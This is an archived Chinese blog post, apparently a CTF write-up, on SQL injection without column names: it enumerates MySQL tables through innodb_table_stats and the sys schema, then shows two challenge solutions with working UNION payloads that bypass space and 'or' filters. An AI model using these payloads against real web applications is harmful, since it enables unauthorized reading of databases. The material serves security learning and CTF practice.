---
title: SQL无列名注入
author: cl1mb3r
blog_name: cl1mb3r的小站
blog_url: https://c11mb3r.github.io/
source_url: https://c11mb3r.github.io/2024/03/01/SQL%E6%97%A0%E5%88%97%E6%98%8E%E6%B3%A8%E5%85%A5
published_at: '2024-03-01'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags: []
summary: 大佬博客 为什么需要无列名注入 我们常用的SQL注入方法是通过infomation_schema这个默认数据库来实现，但是如果过滤了此数据库我们就不能通过这个库来查出表名和列名，不过我们还可以通过两种方法查出表名： 1.InnoDb引擎：
  从MYSQL5.5.8开始，InnoDB成为其默认存储引擎。而在MYSQL5.6...
license: 版权归原作者所有
content_hash: sha256:1e3fd7cc24efd82f264f4347af2a6c0f0713d78e827b26e1d5c99cbe77402da3
---

> **原文标题**：SQL无列名注入
> **作者 / 博客**：cl1mb3r（[cl1mb3r的小站](https://c11mb3r.github.io/)）
> **原文链接**：<https://c11mb3r.github.io/2024/03/01/SQL%E6%97%A0%E5%88%97%E6%98%8E%E6%B3%A8%E5%85%A5>
> **发布日期**：2024-03-01 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[大佬博客](https://blog.csdn.net/Jayjay___/article/details/132956870?spm=1001.2014.3001.5502)

# 为什么需要无列名注入

我们常用的`SQL注入`方法是通过`infomation_schema`这个默认数据库来实现，但是如果过滤了此数据库我们就不能通过这个库来查出表名和列名，不过我们还可以通过两种方法查出表名：

1.InnoDb引擎：

从MYSQL5.5.8开始，InnoDB成为其默认存储引擎。而在MYSQL5.6以上的版本中，inndb增加了`innodb_index_stats`和`innodb_table_stats`两张表（`mysql.innodb_table_stats`），这两张表中都存储了数据库和其数据表的信息，但是没有存储列名。高版本的 mysql 中，还有 INNODB_TABLES 及 INNODB_COLUMNS 中记录着表结构。

```sql
select group_concat(table_name) from mysql.innodb_table_stats;
```

2.sys数据库

在5.7以上的MYSQL中，新增了sys数据库，该库的基础数据来自information_schema和performance_chema，其本身不存储数据。可以通过其中的schema_auto_increment_columns（`sys.schema_auto_increment_columns`）来获取表名。

但是这两种方法只能查出表名，无法查出列名，这时候就需要我们使用无列名注入。

# 无列名注入的使用条件

适用于只能查询到数据表，但是无法查询数据列名的情况。

# 试验展示

正常查询user表的sql语句是`select * from user;`

![image-20240301101134498](./images/01.webp)

用联合查询的方式查询表中的数据`select 1,2,3 union select * from user;`很明显创建了虚拟数据（虚拟字段值123和虚拟表），虚拟表列名变成了123.

![image-20240301101309141](./images/02.webp)

只查一个列的字段值的话我们可以用：

```sql
select `2` from (select 1,2,3 union select * from user)xxx;
```

![image-20240301101358425](./images/03.webp)

同时查询多个列

```sql
select concat(`2`,`3`) from (select 1,2,3 union select * from user)xxx;
```

![image-20240301101425291](./images/04.webp)

当反引号也被过滤的时候，我们可以使用`as`取别名进行绕过

```sql
select 1 as a,2 as b,3 as c union select * from user;
```

![image-20240301101518978](./images/05.webp)

```sql
select b from (select 1 as a,2 as b,3 as c union select * from user)xxx;
```

![image-20240301101538291](./images/06.webp)

# CTF实战

## [HNCTF 2022 WEEK2]easy_sql

开题发现是简单的sql注入

fuzz一下，发现过滤了空格，or还有一些其他东西

```sql
1'/**/union/**/select/**/1,2,3/**/where/**/'1
```

![image-20240301153443993](./images/07.webp)

发现回显点是3

因为过滤了`or`，我们无法使用`infomation_schema`，这时候采用一下的payload查询

```sql
1'/**/union/**/select/**/1,2,group_concat(database_name)/**/from/**/mysql.innodb_table_stats/**/where/**/'1
```

![image-20240301153652895](./images/08.webp)

查询到数据库`ctf,ctftraining,ctftraining,ctftraining,mysql`

进一步查询库名。

```sql
1'/**/union/**/select/**/1,2,group_concat(table_name)/**/from/**/mysql.innodb_table_stats/**/where/**/'1
```

![image-20240301153753072](./images/09.webp)

查询到库名`ccctttfff,flag,news,users,gtid_slave_pos`

接下来就是无列名注入。

```sql
1'union/**/select/**/1,2,`1`/**/from/**/(select/**/1/**/union/**/select/**/*/**/from/**/ctftraining.flag)n/**/where/**/'1
```

![image-20240301154211629](./images/10.webp)

## [SICTF Round3] hacker

根据提示，flag在flag表内。

fuzz一下，同样过滤了or，这里也是使用无列名注入。

```sql
1'/**/union/**/select/**/group_concat(`2`)/**/from/**/(select/**/1,2/**/union/**/select/**/*/**/from/**/flag)n/**/%23
```
